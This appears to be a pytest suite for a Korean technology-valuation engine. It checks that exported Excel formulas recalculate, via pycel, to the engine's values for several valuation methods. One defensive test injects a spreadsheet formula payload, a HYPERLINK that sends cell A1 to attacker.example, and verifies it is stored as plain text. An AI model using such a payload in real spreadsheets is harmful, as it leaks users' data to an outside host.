"""엑셀 동치성: 내보낸 수식을 pycel로 재계산한 값이 엔진 결과와 같아야 한다."""

from __future__ import annotations

import math
from pathlib import Path
from typing import Any

import pytest
from openpyxl import load_workbook
from pycel import ExcelCompiler

from tve_engine import ValuationInput, evaluate_full, load_input
from tve_engine.xlsx import CALC, COST, FIRST_PERIOD_COL, MARKET, RNPV, ROYALTY, export_xlsx

from .conftest import ENGINE_DIR, EXAMPLE, GOLDEN_DIR, make_input
from .test_golden import _load

CASES: list[tuple[str, ValuationInput]] = [("example", load_input(EXAMPLE))]
CASES += [
    (p.stem, ValuationInput.model_validate(_load(p)["input"]))
    for p in sorted(GOLDEN_DIR.glob("*.yaml"))
]
CASES += [
    ("floor_rounding", make_input({"economic_life": {"years": 2.7, "rounding": "floor"}})),
    (
        "growth_mid_year",
        make_input(
            {
                "revenue": {"method": "growth", "values": [], "growth_rates": [0.2, -0.1, 0.05]},
                "discounting": {"convention": "mid_year"},
            }
        ),
    ),
    ("loss_years", make_input({"operating": {"cogs_ratio": [0.9, 0.7, 0.5]}})),
    (
        "rnpv_general",
        make_input(
            {
                "economic_life": {"years": 3, "commercialization_lead_years": 2},
                "revenue": {"values": [0, 50, 100, 120, 130]},
                "rnpv": {
                    "variant": "general",
                    "stages": [
                        {"name": "임상2상", "years": 1, "success_rate": 0.3},
                        {"name": "임상3상", "years": 1, "success_rate": 0.6},
                    ],
                },
            }
        ),
    ),
    (
        "cost_rates",
        make_input(
            {
                "cost": {
                    "method": "reproduction",
                    "items": [
                        {"name": "인건비", "amount": 300, "target_share": 0.5},
                        {"name": "장비", "amount": 120, "restatement": 1.1},
                    ],
                    "opportunity_cost": {"rate": 0.05, "years": 3},
                    "functional_obsolescence": {"rate": 0.1},
                    "economic_obsolescence": {"elapsed_years": 2, "useful_life_years": 8},
                }
            }
        ),
    ),
    (
        "market_cases",
        make_input(
            {
                "market": {
                    "aggregation": "median",
                    "comparables": [
                        {
                            "name": "A",
                            "price": 400,
                            "time_factor": 1.05,
                            "adjustments": [
                                {"factor": "기술성", "ratio": 1.1},
                                {"factor": "권리성", "ratio": 0.9},
                            ],
                        },
                        {"name": "B", "price": 500},
                        {"name": "C", "price": 300, "adjustments": [{"factor": "x", "ratio": 1.5}]},
                        {"name": "D", "price": 900, "adopted": False},
                    ],
                },
                "conclusion": {
                    "method": "weighted",
                    "weights": {"기술요소법": 1, "시장접근법": 3},
                    "rationale": "시험",
                },
            }
        ),
    ),
    (
        "lead_prorate",
        make_input(
            {
                "economic_life": {
                    "years": 1.5,
                    "rounding": "prorate",
                    "commercialization_lead_years": 1,
                }
            }
        ),
    ),
    # Phase E2: 연중 평가기준일, 법적 상한 반올림, 기중 할인 투자액 회수
    (
        "mid_year_valuation_date",
        make_input(
            {"meta": {"valuation_date": "2027-06-30"}, "discounting": {"convention": "mid_year"}}
        ),
    ),
    (
        "legal_cap_round",
        make_input(
            {
                "economic_life": {"years": 5, "legal_remaining_years": 3.5},
                "revenue": {"values": [1000] * 5},
                "operating": {"capex_ratio": 0.1},
            }
        ),
    ),
]


def _transfer_partial() -> ValuationInput:
    # 로열티공제법 + 누진세율 + 1년 미만 마지막 기간 (V11)
    data = load_input(ENGINE_DIR / "examples" / "tech_transfer_example.yaml").model_dump(
        mode="json"
    )
    data["economic_life"]["rounding"] = "prorate"
    data["economic_life"]["legal_remaining_years"] = 4.5
    return ValuationInput.model_validate(data)


CASES.append(("transfer_partial_period", _transfer_partial()))
# Phase Q 선택 방식: 진부화 순차 차감, 시장접근법 합 조정, 준비기간 운전자본 유지
CASES.append(
    (
        "cost_sequential",
        make_input(
            {
                "cost": {
                    "method": "replacement",
                    "items": [{"name": "인건비", "amount": 300}],
                    "functional_obsolescence": {"rate": 0.2},
                    "economic_obsolescence": {"rate": 0.1},
                    "obsolescence_order": "sequential",
                }
            }
        ),
    )
)
CASES.append(
    (
        "market_additive",
        make_input(
            {
                "market": {
                    "adjustment": "add",
                    "aggregation": "mean",
                    "comparables": [
                        {
                            "name": "A",
                            "price": 400,
                            "adjustments": [
                                {"factor": "기술성", "ratio": 1.1},
                                {"factor": "권리성", "ratio": 0.9},
                                {"factor": "시장성", "ratio": 1.2},
                            ],
                        },
                        {"name": "B", "price": 500},
                    ],
                }
            }
        ),
    )
)
for _mode in ("release", "hold"):
    CASES.append(
        (
            f"nwc_idle_{_mode}",
            make_input(
                {
                    "economic_life": {"years": 3, "commercialization_lead_years": 2},
                    "revenue": {"values": [0, 0, 100, 120, 130]},
                    "operating": {"nwc_ratio": 0.15, "nwc_idle": _mode},
                }
            ),
        )
    )
CASES.append(
    (
        "capex_industry_average",
        make_input(
            {
                "operating": {
                    "capex_ratio": 0.0,
                    "capex_method": "industry_average",
                    "asset_intensity": 0.45,
                    "capex_rationale": "사업주체 미확정, 업종 평균 재무정보 사용",
                },
                "economic_life": {"years": 2.6, "rounding": "prorate"},
            }
        ),
    )
)

ROW_FIELDS = [
    "revenue",
    "cogs",
    "sga",
    "ebit",
    "tax",
    "nopat",
    "depreciation",
    "capex",
    "nwc",
    "delta_nwc",
    "fcf_annual",
    "investment_recovery",
    "fcf_period",
    "tech_fcf",
    "discount_factor",
    "business_pv",
    "tech_pv",
]


def _close(a: float, b: float) -> bool:
    return math.isclose(a, b, rel_tol=1e-9, abs_tol=1e-9)


@pytest.mark.parametrize(("name", "inp"), CASES, ids=[c[0] for c in CASES])
def test_xlsx_recalculates_to_engine_values(name: str, inp: ValuationInput, tmp_path: Path) -> None:
    evaluation = evaluate_full(inp)
    result = evaluation.result
    path = export_xlsx(evaluation, tmp_path / f"{name}.xlsx")

    xl = ExcelCompiler(filename=str(path))
    wb = load_workbook(path)
    calc = wb[CALC]
    row_of = {calc.cell(r, 1).value: r for r in range(1, calc.max_row + 1)}

    tech_value = xl.evaluate(f"{CALC}!{_addr(FIRST_PERIOD_COL, row_of['기술가치'])}")
    assert _close(tech_value, result.tech_value), (tech_value, result.tech_value)

    labels = {
        "revenue": "매출",
        "cogs": "매출원가",
        "sga": "판매비와관리비",
        "ebit": "영업이익",
        "tax": "법인세",
        "nopat": "세후 영업이익",
        "depreciation": "감가상각비",
        "capex": "자본적지출",
        "nwc": "순운전자본",
        "delta_nwc": "순운전자본 증가",
        "fcf_annual": "연간 FCF",
        "investment_recovery": "투자액 회수",
        "fcf_period": "기간 FCF",
        "tech_fcf": "기술 현금흐름",
        "discount_factor": "할인계수",
        "business_pv": "사업 현금흐름 현재가치",
        "tech_pv": "기술 현금흐름 현재가치",
    }
    for i, row in enumerate(result.table):
        for field in ROW_FIELDS:
            cell = _addr(FIRST_PERIOD_COL + i, row_of[labels[field]])
            excel_value = xl.evaluate(f"{CALC}!{cell}")
            assert _close(excel_value, getattr(row, field)), (name, row.period.year, field)

    if result.royalty is not None:
        roy = wb[ROYALTY]
        roy_rows = {roy.cell(r, 1).value: r for r in range(1, roy.max_row + 1)}
        label = next(k for k in roy_rows if str(k).startswith("기술가치 (로열티공제법"))
        total = xl.evaluate(f"{ROYALTY}!{_addr(FIRST_PERIOD_COL, roy_rows[label])}")
        assert _close(total, result.royalty.value), (total, result.royalty.value)
        assert _close(xl.evaluate(f"{ROYALTY}!B7"), result.royalty.final_rate)

    if result.cost is not None:
        sheet = wb[COST]
        row = next(
            r
            for r in range(1, sheet.max_row + 1)
            if sheet.cell(r, 1).value == "기술가치 (원가접근법)"
        )
        total = xl.evaluate(f"{COST}!E{row}")
        assert _close(total, result.cost.value), (total, result.cost.value)

    if result.market is not None:
        sheet = wb[MARKET]
        row = next(
            r
            for r in range(1, sheet.max_row + 1)
            if sheet.cell(r, 1).value == "기술가치 (시장접근법)"
        )
        total = xl.evaluate(f"{MARKET}!E{row}")
        assert _close(total, result.market.value), (total, result.market.value)

    if result.rnpv is not None:
        sheet = wb[RNPV]
        by_label = {sheet.cell(r, 1).value: r for r in range(1, sheet.max_row + 1)}
        label = next(k for k in by_label if str(k).startswith("기술가치 ("))
        total = xl.evaluate(f"{RNPV}!{_addr(FIRST_PERIOD_COL, by_label[label])}")
        assert _close(total, result.rnpv.value), (total, result.rnpv.value)
        prob_row = by_label["신약 승인확률"]
        for i, row in enumerate(result.rnpv.table):
            p = xl.evaluate(f"{RNPV}!{_addr(FIRST_PERIOD_COL + i, prob_row)}")
            assert _close(p, row.approval_probability), (row.period.year, p)


def test_xlsx_summary_difference_is_zero(tmp_path: Path) -> None:
    evaluation = evaluate_full(load_input(EXAMPLE))
    path = export_xlsx(evaluation, tmp_path / "example.xlsx")
    xl = ExcelCompiler(filename=str(path))
    assert abs(xl.evaluate("요약!B8")) < 1e-9


def test_xlsx_inputs_drive_recalculation(tmp_path: Path) -> None:
    """입력 시트의 할인율을 바꾸면 엑셀 결과가 엔진 재계산 결과와 같게 움직인다."""
    evaluation = evaluate_full(make_input())
    path = export_xlsx(evaluation, tmp_path / "base.xlsx")
    wb = load_workbook(path)
    ws = wb["입력"]
    # 섹션 제목도 "할인율"이므로 값이 있는 행을 찾는다
    rate_row = next(
        r
        for r in range(1, ws.max_row + 1)
        if ws.cell(r, 1).value == "할인율" and ws.cell(r, 2).value is not None
    )
    ws.cell(rate_row, 2, 0.25)
    edited = tmp_path / "edited.xlsx"
    wb.save(edited)

    xl = ExcelCompiler(filename=str(edited))
    calc = load_workbook(edited)[CALC]
    total_row = next(r for r in range(1, calc.max_row + 1) if calc.cell(r, 1).value == "기술가치")
    recalculated = xl.evaluate(f"{CALC}!{_addr(FIRST_PERIOD_COL, total_row)}")
    expected = evaluate_full(make_input({"discount_rate": {"rate": 0.25}})).result.tech_value
    assert _close(recalculated, expected)


def _addr(col: int, row: int) -> str:
    from openpyxl.utils import get_column_letter

    return f"{get_column_letter(col)}{row}"


def test_xlsx_user_text_is_never_a_formula(tmp_path: Path) -> None:
    """수식 주입: 평가명이 '='로 시작해도 텍스트로 들어가고, 계산 수식은 그대로다."""
    inp = load_input(EXAMPLE)
    evil = '=HYPERLINK("http://attacker.example/?"&A1,"click")'
    inp = inp.model_copy(update={"meta": inp.meta.model_copy(update={"name": evil})})
    path = export_xlsx(evaluate_full(inp), tmp_path / "evil.xlsx")
    wb = load_workbook(path)
    found = False
    for ws in wb.worksheets:
        for row in ws.iter_rows():
            for cell in row:
                if cell.value == evil:
                    found = True
                    assert cell.data_type == "s", f"{ws.title}!{cell.coordinate}"
    assert found
    # 계산은 여전히 수식으로 다시 계산된다
    assert any(
        c.data_type == "f" for row in wb[CALC].iter_rows() for c in row if c.value is not None
    )


@pytest.mark.parametrize(
    "example", ["tech_transfer_example.yaml", "in_kind_example.yaml", "ip_collateral_example.yaml"]
)
def test_xlsx_conclusion_and_in_kind_recalculate(example: str, tmp_path: Path) -> None:
    """최종 평가액(복수 방법 결론)과 현물출자 비율도 엑셀 수식으로 재계산된다."""
    from tve_engine.xlsx import IN_KIND, SUMMARY

    inp = load_input(ENGINE_DIR / "examples" / example)
    evaluation = evaluate_full(inp)
    result = evaluation.result
    path = export_xlsx(evaluation, tmp_path / "c.xlsx")
    wb = load_workbook(path)
    assert wb.calculation.fullCalcOnLoad
    xl = ExcelCompiler(filename=str(path))
    summary = wb[SUMMARY]
    labels = {summary.cell(r, 1).value: r for r in range(1, summary.max_row + 1)}
    text = " ".join(str(c.value) for row in summary.iter_rows() for c in row if c.value)
    assert "ip_collateral" not in text and "kr-guide" not in text
    if result.conclusion is not None:
        row = labels["최종 평가액 (복수 방법 결론, 엑셀 재계산)"]
        assert _close(xl.evaluate(f"{SUMMARY}!B{row}"), result.conclusion.value)
    if result.in_kind is not None:
        ik = result.in_kind
        assert _close(xl.evaluate(f"{IN_KIND}!B4"), ik.concluded_value)
        assert _close(xl.evaluate(f"{IN_KIND}!B7"), ik.coverage)


def test_xlsx_weighted_conclusion_follows_method_cells(tmp_path: Path) -> None:
    from tve_engine.xlsx import SUMMARY

    data = load_input(ENGINE_DIR / "examples" / "tech_transfer_example.yaml").model_dump(
        mode="json"
    )
    data["conclusion"] = {
        "method": "weighted",
        "weights": {"기술요소법": 1, "로열티공제법": 3},
        "external": [{"method": "거래사례비교법", "value": 50.0, "weight": 1}],
        "rationale": "가중평균",
    }
    evaluation = evaluate_full(ValuationInput.model_validate(data))
    path = export_xlsx(evaluation, tmp_path / "w.xlsx")
    summary = load_workbook(path)[SUMMARY]
    row = next(
        r
        for r in range(1, summary.max_row + 1)
        if summary.cell(r, 1).value == "최종 평가액 (복수 방법 결론, 엑셀 재계산)"
    )
    xl = ExcelCompiler(filename=str(path))
    assert evaluation.result.conclusion is not None
    assert _close(xl.evaluate(f"{SUMMARY}!B{row}"), evaluation.result.conclusion.value)


def test_xlsx_rnpv_stage_years_drive_probabilities(tmp_path: Path) -> None:
    """rNPV 시트의 단계 기간을 바꾸면 연도별 단계·승인확률이 엔진 재계산과 같게 움직인다 (E4)."""
    base = dict(CASES)["rnpv_general"]
    path = export_xlsx(evaluate_full(base), tmp_path / "rnpv.xlsx")
    data = base.model_dump(mode="json")
    assert data["rnpv"]["stages"][0]["years"] == 1
    data["rnpv"]["stages"][0]["years"] = 2
    changed = evaluate_full(ValuationInput.model_validate(data)).result.rnpv
    assert changed is not None

    wb = load_workbook(path)
    sheet = wb[RNPV]
    by_label = {sheet.cell(r, 1).value: r for r in range(1, sheet.max_row + 1)}
    xl = ExcelCompiler(filename=str(path))
    xl.evaluate(f"{RNPV}!C4")  # pycel: 바꿀 칸을 먼저 셀 지도에 올린다
    xl.set_value(f"{RNPV}!C4", 2)
    for i, row in enumerate(changed.table):
        col = FIRST_PERIOD_COL + i
        p = xl.evaluate(f"{RNPV}!{_addr(col, by_label['신약 승인확률'])}")
        assert _close(p, row.approval_probability), (row.period.year, p)
        assert xl.evaluate(f"{RNPV}!{_addr(col, by_label['개발 단계'])}") == row.stage


def _all_methods(example: str, conclusion: str) -> ValuationInput:
    from tve_engine.io import read_document

    examples = ENGINE_DIR / "examples"
    data = read_document(examples / example)
    data.pop("conclusion", None)
    data["royalty"] = read_document(examples / "tech_transfer_example.yaml")["royalty"]
    data["cost"] = {
        "method": "historical",
        "rationale": "참고",
        "items": [{"name": "개발비", "amount": 250, "source": "결산"}],
        "opportunity_cost": {"rate": 0.05, "years": 2, "rationale": "자본비용"},
        "obsolescence_order": "sequential",
        "functional_obsolescence": {"rate": 0.1, "rationale": "대체기술"},
        "economic_obsolescence": {"elapsed_years": 2, "useful_life_years": 10, "rationale": "경과"},
    }
    data["market"] = {
        "rationale": "유사 거래",
        "adjustment": "add",
        "comparables": [
            {
                "name": "A",
                "price": 400,
                "source": "NTB",
                "adjustments": [{"factor": "기술성", "ratio": 1.1, "rationale": "성능"}],
            },
            {"name": "B", "price": 450, "source": "NTB"},
        ],
    }
    methods = ["기술요소법", "로열티공제법", "원가접근법", "시장접근법"]
    if conclusion == "weighted":
        data["conclusion"] = {
            "method": "weighted",
            "weights": dict.fromkeys(methods, 1),
            "rationale": "동일 비중",
        }
    elif conclusion == "selected":
        data["conclusion"] = {
            "method": "selected",
            "selected": "시장접근법",
            "rationale": "사례 충분",
        }
    return ValuationInput.model_validate(data)


@pytest.mark.parametrize(
    "example", ["ip_collateral_example.yaml", "tech_transfer_example.yaml", "in_kind_example.yaml"]
)
@pytest.mark.parametrize("conclusion", ["weighted", "selected", "none"])
def test_xlsx_all_methods_recalculate(example: str, conclusion: str, tmp_path: Path) -> None:
    """네 방법을 모두 켠 평가: 방법별 값·최종 평가액·현물출자 평가액이 재계산되고,
    민감도 시트에 로열티공제법 민감도가 함께 실린다 (Phase T)."""
    from tve_engine.xlsx import IN_KIND, SENSITIVITY, SUMMARY

    evaluation = evaluate_full(_all_methods(example, conclusion))
    r = evaluation.result
    path = export_xlsx(evaluation, tmp_path / "all.xlsx")
    wb = load_workbook(path)
    xl = ExcelCompiler(filename=str(path))
    summary = wb[SUMMARY]
    row = {summary.cell(i, 1).value: i for i in range(1, summary.max_row + 1)}

    def value(label: str) -> float:
        return float(xl.evaluate(f"{SUMMARY}!B{row[label]}"))

    assert r.royalty is not None and r.cost is not None and r.market is not None
    expected = {
        "기술가치 — 기술요소법 (엑셀 재계산)": r.tech_value,
        "기술가치 — 로열티공제법 (엑셀 재계산)": r.royalty.value,
        "기술가치 — 원가접근법 (엑셀 재계산)": r.cost.value,
        "기술가치 — 시장접근법 (엑셀 재계산)": r.market.value,
    }
    for label, engine_value in expected.items():
        assert _close(value(label), engine_value), label
    final = (
        "최종 평가액 (복수 방법 결론, 엑셀 재계산)"
        if r.conclusion is not None
        else "최종 평가액 (결론 방식 미정: 기술요소법 값)"
    )
    assert _close(value(final), r.concluded_value)
    if r.in_kind is not None:
        assert _close(xl.evaluate(f"{IN_KIND}!B4"), r.concluded_value)

    sens = [str(c.value) for row_ in wb[SENSITIVITY].iter_rows() for c in row_ if c.value]
    assert "민감도 분석 — 기술요소법 (엔진 계산값)" in sens
    assert "민감도 분석 — 로열티공제법 (엔진 계산값)" in sens
    royalty_points = [p.tech_value for s in r.royalty.sensitivity for p in s.points]
    numbers = {
        round(float(c.value), 9)
        for row_ in wb[SENSITIVITY].iter_rows()
        for c in row_
        if isinstance(c.value, int | float)
    }
    assert all(round(v, 9) in numbers for v in royalty_points if v is not None)


def test_xlsx_single_method_has_no_undecided_conclusion_row(tmp_path: Path) -> None:
    from tve_engine.xlsx import SUMMARY

    path = export_xlsx(evaluate_full(load_input(EXAMPLE)), tmp_path / "one.xlsx")
    labels = [c.value for c in load_workbook(path)[SUMMARY]["A"] if c.value]
    assert not any(str(x).startswith("최종 평가액 (결론 방식 미정") for x in labels)


_STAGES = [
    {"name": "임상2상", "years": 2, "success_rate": 0.3},
    {"name": "NDA", "years": 1, "success_rate": 0.9},
]


def _phase_u_input(conclusion: dict[str, Any], **extra: Any) -> ValuationInput:
    from tve_engine.io import read_document

    data = read_document(ENGINE_DIR / "examples" / "in_kind_example.yaml")
    model2 = read_document(ENGINE_DIR / "tests/golden/g7_royalty_model2_guide_example.yaml")
    data["royalty"] = model2["input"]["royalty"]
    data["rnpv"] = {"variant": "general", "stages": _STAGES, **extra}
    data["conclusion"] = {"rationale": "검토", **conclusion}
    return ValuationInput.model_validate(data)


_EXTERNAL = [{"method": "경매사례법", "value": 200.0, "weight": 1, "rationale": "감정평가서"}]


@pytest.mark.parametrize(
    "conclusion",
    [
        {"method": "manual", "value": 180, "external": _EXTERNAL},
        {"method": "selected", "selected": "경매사례법", "external": _EXTERNAL},
        {"method": "weighted", "weights": {"rNPV": 1, "로열티공제법": 2}, "external": _EXTERNAL},
    ],
    ids=["manual", "external-selected", "weighted"],
)
def test_xlsx_model2_rnpv_external_recalculate(conclusion: dict[str, Any], tmp_path: Path) -> None:
    """모델 Ⅱ·rNPV·외부 방법: 값이 재계산되고, 외부 방법 금액이 요약 시트에 보인다 (Phase U)."""
    from tve_engine.xlsx import IN_KIND, SUMMARY

    evaluation = evaluate_full(_phase_u_input(conclusion))
    r = evaluation.result
    path = export_xlsx(evaluation, tmp_path / "u.xlsx")
    ws = load_workbook(path)[SUMMARY]
    row = {ws.cell(i, 1).value: i for i in range(1, ws.max_row + 1)}
    xl = ExcelCompiler(filename=str(path))

    def value(label: str) -> float:
        return float(xl.evaluate(f"{SUMMARY}!B{row[label]}"))

    assert r.royalty is not None and r.rnpv is not None
    assert _close(value("기술가치 — 로열티공제법 (엑셀 재계산)"), r.royalty.value)
    assert _close(value("기술가치 — rNPV (엑셀 재계산)"), r.rnpv.value)
    final = "최종 평가액 (복수 방법 결론, 엑셀 재계산)"
    assert _close(value(final), r.concluded_value)
    assert _close(xl.evaluate(f"{IN_KIND}!B4"), r.concluded_value)

    external = row["기술가치 — 경매사례법 (외부 입력값)"]
    assert ws.cell(external, 2).value == 200.0
    if conclusion["method"] != "manual":  # 외부 금액을 고치면 결론과 현물출자 평가액이 따라 바뀐다
        weight = next(o.weight for o in r.conclusion.outcomes if o.method == "경매사례법")  # type: ignore[union-attr]
        xl.set_value(f"{SUMMARY}!B{external}", 300.0)
        expected = r.concluded_value + 100 * (weight or 0)
        assert _close(value(final), expected)
        assert _close(xl.evaluate(f"{IN_KIND}!B4"), expected)
